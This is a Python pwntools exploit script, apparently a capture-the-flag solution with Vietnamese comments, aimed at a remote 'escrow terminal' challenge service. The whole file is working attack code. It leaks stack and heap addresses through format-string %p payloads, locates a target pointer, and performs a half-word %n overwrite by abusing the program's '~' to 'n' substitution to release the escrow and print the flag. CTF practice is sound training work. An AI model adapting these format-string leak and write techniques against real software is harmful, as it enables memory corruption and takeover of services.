from pwn import *
# context.log_level = "debug"
# io = process("./1782035633_riffhack_escrow_terminal")
io = remote("159.65.221.238", 1337)

def send_note(payload):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"width> ", b"10")
    io.sendlineafter(b"note> ", payload)

def review_note():
    io.sendlineafter(b"> ", b"3")
    io.recvuntil(b"[buyer note review]\n")
    return io.recvline().decode().strip().split(".")

log.info("Bắt đầu leak các địa chỉ trên Stack...")
leaks = []

# Leak từ vị trí %1$p đến %40$p
for start in range(1, 40, 10):
    payload = ".".join([f"%{i}$p" for i in range(start, start+10)])
    send_note(payload.encode())
    res = review_note()
    for idx_offset, val_str in enumerate(res):
        try:
            if val_str.startswith('0x'):
                leaks.append((start + idx_offset, int(val_str, 16)))
        except:
            pass

bss_idx = None
vault_addr = None

# 1. Tìm index của con trỏ &DAT_100008000
# Dựa vào đặc điểm: có 3 con trỏ liên tiếp cách nhau đúng 2 byte (A, A+2, A+4)
for i in range(1, 40):
    v1 = next((v for idx, v in leaks if idx == i), None)
    v2 = next((v for idx, v in leaks if idx == i+1), None)
    v3 = next((v for idx, v in leaks if idx == i+2), None)
    
    if v1 and v2 and v3:
        if v2 == v1 + 2 and v3 == v2 + 2:
            bss_idx = i
            log.success(f"Tìm thấy &DAT_100008000 ở Index: %{bss_idx}$p ({hex(v1)})")
            break

# 2. Tìm địa chỉ Vault (Heap gốc)
# Dựa vào đặc điểm: các con trỏ heap chứa (vault+7), (vault+0x13), (vault+0x21), (vault+0x2d)
for idx, val in leaks:
    if val < 0x100000000 or val > 0x7f0000000000: 
        continue
    if bss_idx and idx in [bss_idx, bss_idx+1, bss_idx+2]: 
        continue
        
    # Kiểm tra xem có giá trị nào bằng val + 12 không
    v_plus_12 = next((v for i, v in leaks if v == val + 12), None)
    if v_plus_12:
        # Nếu đuôi là 7 thì đây là vault + 7
        if (val & 0xF) == 0x7:
            vault_addr = val - 7
        # Nếu đuôi là 1 thì đây là vault + 0x21
        elif (val & 0xF) == 0x1:
            vault_addr = val - 0x21
            
        if vault_addr:
            log.success(f"Tìm thấy Vault Address: {hex(vault_addr)} từ leak {hex(val)}")
            break

if bss_idx is None or vault_addr is None:
    log.error("Không thể nhận diện động các địa chỉ. Vui lòng chạy lại!")
    exit(1)

# 3. Tính toán giá trị cần ghi đè (Vault + 0x28)
target_val = (vault_addr + 0x28) & 0xFFFF
log.info(f"Target value để ghi đè (Half-word write): {target_val}")

# 4. Ghi đè con trỏ sử dụng lổ hổng thay thế '~' thành 'n'
payload2 = f"%{target_val}c%{bss_idx}$h~"
send_note(payload2.encode())

log.info("Chạy Option 4: Thay thế '~' thành 'n' và sinh checksum...")
io.sendlineafter(b"> ", b"4")

log.info("Chạy Option 3: Kích hoạt _printf overwrite bộ nhớ...")
io.sendlineafter(b"> ", b"3")

log.info("Chạy Option 5: Xác nhận Release Escrow lấy FLAG...")
io.sendlineafter(b"> ", b"5")

print(io.recvall(timeout=2).decode())